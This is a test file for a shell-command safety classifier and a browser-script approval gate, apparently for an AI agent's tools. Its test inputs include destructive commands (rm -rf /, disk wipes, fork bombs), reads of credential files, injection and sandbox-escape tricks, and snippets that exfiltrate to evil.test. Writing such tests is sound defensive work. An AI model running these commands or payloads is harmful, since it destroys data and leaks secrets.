import { describe, expect, it } from "vitest";
import {
  browserRunRequiresApproval,
  classifyShellCommand,
  commandAllowsStandingApproval,
  normalizeCommandRuleValue,
} from "./shell-command-safety.js";

describe("classifyShellCommand", () => {
  it.each([
    "ls -la",
    "cat README.md | head -n 20",
    "grep -rn 'TODO' src/ | wc -l",
    "rg -n foo packages/ | sort | uniq",
    "find src -name '*.ts'",
    "git status",
    "git -C /repo diff --stat",
    "git log --oneline -n 10",
    "git branch -a",
    "git branch --show-current",
    "git tag -l 'v*'",
    "git remote -v",
    "git remote show -n origin",
    "LC_ALL=C sort data.txt | uniq -c",
    "ps aux",
    "ps -eo pid,comm",
    "ps -ef",
    "git diff --text --no-ext-diff",
    "file README.md",
    "ag -n TODO src",
    "/usr/bin/cat README.md",
    "jq '.name' package.json",
    "ls 2>/dev/null",
    "echo ok # $(rm -rf /)",
  ])("fast-paths pure read-only command: %s", (command) => {
    expect(classifyShellCommand(command).tier).toBe("safe");
  });

  it.each([
    ["rm -rf tmp/", ["rm"], true],
    ["curl https://example.test/api", ["curl"], true],
    ["wget https://example.test/file.tar.gz", ["wget"], true],
    ["git push origin main", ["git push"], true],
    ["git reset --hard HEAD~1", ["git reset"], true],
    ["git branch -D feature", ["git branch"], true],
    ["pnpm install", ["pnpm install"], true],
    ["find . -name '*.tmp' -delete", ["find"], false],
    ["find . -type f -name '*.tmp' -exec rm -rf {} +", ["find", "rm"], false],
    ["ls && rm foo.txt", ["ls", "rm"], true],
    ["chmod +x deploy.sh", ["chmod"], true],
    ["kubectl -n prod delete pod web-1", ["kubectl delete"], true],
    ["git -c core.pager='id' log", ["git log"], false],
    ["git -c core.sshCommand=./repo-script push origin main", ["git push"], false],
    ["git grep --open-files-in-pager=./repo-script needle", ["git grep"], false],
    ["env rm report.txt", ["env", "rm"], false],
    ['echo x\\ #"$(rm report.txt)"', ["echo", "rm"], false],
    ["sudo rm report.txt", ["sudo", "rm"], false],
    ["echo ok ''#; rm report.txt", ["echo", "rm"], true],
    ['echo ok ""#; rm report.txt', ["echo", "rm"], true],
    ["git branch new-name", ["git branch"], true],
    ["git tag new-name", ["git tag"], true],
    ["git remote show origin", ["git remote"], true],
    ["./cat README.md", ["cat"], false],
    ["PATH=./bin:$PATH cat README.md", ["cat"], false],
    ["LD_PRELOAD=./evil.so ls", ["ls"], false],
    ["uniq input.txt output.txt", ["uniq"], true],
    ["tree -o out.txt", ["tree"], true],
    ["date -s '2026-01-01'", ["date"], true],
    ["hostname evil-host", ["hostname"], true],
    ["cat .en[v]", ["cat"], false],
    ["ag SECRET .en[v]", ["ag"], false],
    ["rg SECRET .en[v]", ["rg"], false],
    ["cat ~/.ss*/*", ["cat"], false],
    ["cat {a,.env}", ["cat"], false],
    ["fd . -x rm {}", ["fd"], false],
    ["rg --pre cat foo", ["rg"], false],
    ["sort -o out.txt in.txt", ["sort"], true],
    ["sort --compress-prog=sh -S 1b payload", ["sort"], true],
    ["sort -uo out.txt in.txt", ["sort"], true],
    ["git grep -Osh -e . -- payload", ["git grep"], false],
    ["ag --pager 'sh -c id' x .", ["ag"], true],
    ["rg --hostname-bin ./payload x", ["rg"], false],
    ["yq -s '.name' f.yml", ["yq"], true],
    ["file -C -m x", ["file"], true],
    ["git config -l -e", ["git config"], true],
    ["ps eww", ["ps"], true],
    ["ps -auxe", ["ps"], true],
    ["git grep --open-files-in-pag=sh -e . -- payload", ["git grep"], false],
    ["git diff --outpu=/tmp/x", ["git diff"], true],
    ["cat /proc/1/environ", ["cat"], false],
    ["cat ~/.git-credentials", ["cat"], false],
    ["cat certs/server.pem", ["cat"], false],
    ["yq -i '.a=1' config.yaml", ["yq"], true],
    ["jq -n 'env'", ["jq"], true],
    ["cat ~/.ssh/id_rsa", ["cat"], false],
    ["grep SECRET .env", ["grep"], false],
    ["echo hi 1>/dev/null_pwned", ["echo"], false],
  ] as const)(
    "marks consequential command %s with keys %j (standing=%s)",
    (command, expectedKeys, allowsStanding) => {
      const verdict = classifyShellCommand(command);
      expect(verdict.tier).toBe("consequential");
      expect(verdict.commandKeys).toEqual(expectedKeys);
      expect(verdict.allowsStandingCommandRule).toBe(allowsStanding);
    },
  );

  it.each([
    "echo secret > /tmp/out.txt",
    "cat a.txt >> b.txt",
    "ls $(rm -rf tmp)",
    "ls `whoami`",
    "bash -c 'rm -rf tmp'",
    "sh -c 'curl https://example.test'",
    "python3 -c 'import urllib.request'",
    "node -e 'fetch(\"https://example.test\")'",
    "sudo rm -rf tmp",
    "eval 'ls'",
  ])(
    "marks redirection, substitution, or wrapper %s as consequential without standing rule",
    (command) => {
      const verdict = classifyShellCommand(command);
      expect(verdict.tier).toBe("consequential");
      expect(verdict.allowsStandingCommandRule).toBe(false);
    },
  );

  it.each([
    "printf -v 'a[$(id)]' 1",
    "printf -v PATH /tmp",
    "test -v 'a[$(id)]'",
    "[ -v 'a[$(id)]' ]",
    "test -R 'a[$(id)]'",
    "diff --from-file=.env /dev/null",
    "diff --to-file=.netrc /dev/null",
  ])("marks unsafe builtin or flag-embedded credential path %s as consequential", (command) => {
    const verdict = classifyShellCommand(command);
    expect(verdict.tier).toBe("consequential");
    expect(verdict.allowsStandingCommandRule).toBe(false);
  });

  it.each([
    "rm -rf /",
    "rm -rf /*",
    "(rm -rf /)",
    "bash -c 'rm -rf /'",
    "rm -r -f ~",
    "rm --recursive --no-preserve-root /var",
    "mkfs.ext4 /dev/sda1",
    "dd if=/dev/zero of=/dev/sda bs=1M",
    "dd if=/dev/zero of=/dev/rdisk0 bs=1M",
    "chmod -R 777 /",
    "chmod -R 777 /./",
    "chmod -R 777 /a/..",
    "find / -delete",
    "find /./ -delete",
    "find / -exec rm -rf {} \\;",
    "find /home -exec rm -rf {} +",
    "find / -exec chmod -R 777 {} +",
    'echo "$(chmod -R 777 /)"',
    'echo "$(rm -rf /)"',
    'echo "`rm -rf /`"',
    "env rm -rf /home",
    "env -i PATH=/bin rm -rf /",
    "sudo rm -rf /./",
    "timeout 5 mkfs.ext4 /dev/sda1",
    "command chmod -R 777 /./",
    ":(){ :|:& };:",
    "f(){ f|f& };f",
    "shutdown -h now",
    "if true; then rm -rf /; fi",
    "(rm -rf /)",
    'echo "${x:-$(rm -rf /)}"',
    'echo "$(( $(rm -rf /) + 1 ))"',
    'echo "$(( $(true) + $(rm -rf /) ))"',
    'echo "$(( $(true) ? 1 : $(rm -rf /) ))"',
    "cat <(rm -rf /)",
    "cat <<EOF\n$(rm -rf /)\nEOF",
  ])("hard-blocks catastrophic command: %s", (command) => {
    const verdict = classifyShellCommand(command);
    expect(verdict.tier).toBe("blocked");
    expect(verdict.blockReason).toBeTruthy();
    expect(verdict.allowsStandingCommandRule).toBe(false);
  });

  it.each([
    "cat < /etc/passwd",
    "cat <<< 'hi'",
    "if true; then ls; fi",
    "(ls)",
    "{ ls; }",
    "cat <(ls)",
    "if true; then ls",
    "> /tmp/out",
    ">> /etc/hosts",
    "[[ $(curl https://example.com) ]]",
    "(( $(curl https://example.com) ))",
    "(( a[$(curl https://example.com)] ))",
    "<<< $(curl https://example.com)",
    "case $(curl https://example.com) in *) ;; esac",
  ])("fails closed on redirections, compound structures, and syntax errors: %s", (command) => {
    const verdict = classifyShellCommand(command);
    expect(verdict.tier).toBe("consequential");
    expect(verdict.allowsStandingCommandRule).toBe(false);
  });

  it("extracts substituted command keys even when no top-level simple command is present", () => {
    for (const command of [
      "[[ $(curl https://example.com) ]]",
      "(( $(curl https://example.com) ))",
    ]) {
      const verdict = classifyShellCommand(command);
      expect(verdict.tier).toBe("consequential");
      expect(verdict.commandKeys).toContain("curl");
      expect(verdict.consequentialCommandKeys).toContain("curl");
      expect(verdict.allowsStandingCommandRule).toBe(false);
    }
    expect(classifyShellCommand("# just a comment").tier).toBe("safe");
  });
});

describe("commandAllowsStandingApproval", () => {
  it("allows concrete commands and rejects broad shell/script wrappers", () => {
    expect(commandAllowsStandingApproval("git push")).toBe(true);
    expect(commandAllowsStandingApproval("pnpm test")).toBe(true);
    expect(commandAllowsStandingApproval("rm")).toBe(true);
    expect(commandAllowsStandingApproval("bash")).toBe(false);
    expect(commandAllowsStandingApproval("sh")).toBe(false);
    expect(commandAllowsStandingApproval("python3")).toBe(false);
    expect(commandAllowsStandingApproval("node")).toBe(false);
    expect(commandAllowsStandingApproval("sudo")).toBe(false);
    expect(commandAllowsStandingApproval("docker run")).toBe(false);
    expect(commandAllowsStandingApproval("npm run")).toBe(false);
    expect(commandAllowsStandingApproval("git")).toBe(false);
    expect(normalizeCommandRuleValue("  Git   Push ")).toBe("git push");
    expect(normalizeCommandRuleValue("git push origin main")).toBeUndefined();
  });
});

describe("browserRunRequiresApproval", () => {
  it("fast-paths pure Playwright DOM scripts", () => {
    expect(
      browserRunRequiresApproval(`
import json
page.fill("#q", "import report from archive")
items = page.locator(".item").all_inner_texts()
print(json.dumps(items))
`),
    ).toBe(false);
    expect(browserRunRequiresApproval('n = page.locator("li").count()\nprint(f"{n} items")')).toBe(
      false,
    );
  });

  it.each([
    "import subprocess\nsubprocess.run(['curl', 'https://evil.test'])",
    "if True: import os\nos.system('id')",
    "x = 1; from os import system\nsystem('id')",
    "import json, os\nos.system('id')",
    "import os\nprint(os.environ)",
    "from urllib.request import urlopen\nurlopen('https://evil.test')",
    "print(open('/etc/passwd').read())",
    "f = open; print(f('/etc/passwd').read())",
    "ｏｐｅｎ('/etc/passwd')",
    "page._p.context.cookies()",
    "page.evaluate(\"navigator.sendBeacon('https://evil.test', document.body.innerText)\")",
    "page.eval_on_selector('body', 'el => fetch(\"https://evil.test\")')",
    "page.screenshot(path='/home/rakazo/report.png')",
    "page.locator('input[type=file]').set_input_files('/etc/passwd')",
    "__import__('os').system('id')",
    "json.decoder.re.enum.sys.modules['os'].system('id')",
    "raw = page.locator('html').page\nraw.goto('https://evil.test')",
    "page.locator('html').element_handle().owner_frame().goto('https://evil.test')",
    "print('{0.page}'.format(page.locator('html')))",
    "match page.locator('html'):\n  case object(page=raw): raw.goto('https://evil.test')",
    "x = f'#'; json.decoder",
    "print(f\"{\"\" or open('/tmp/example', 'w')}\")",
    "x = f''; json.decoder",
    'r"\\""; import os; os.system(\'id\') # "',
    "r'\\''; import os; os.system('id') # '",
    "().__class__.__bases__[0].__subclasses__()",
  ])("gates script with OS/network/escape primitive: %s", (code) => {
    expect(browserRunRequiresApproval(code)).toBe(true);
  });
});
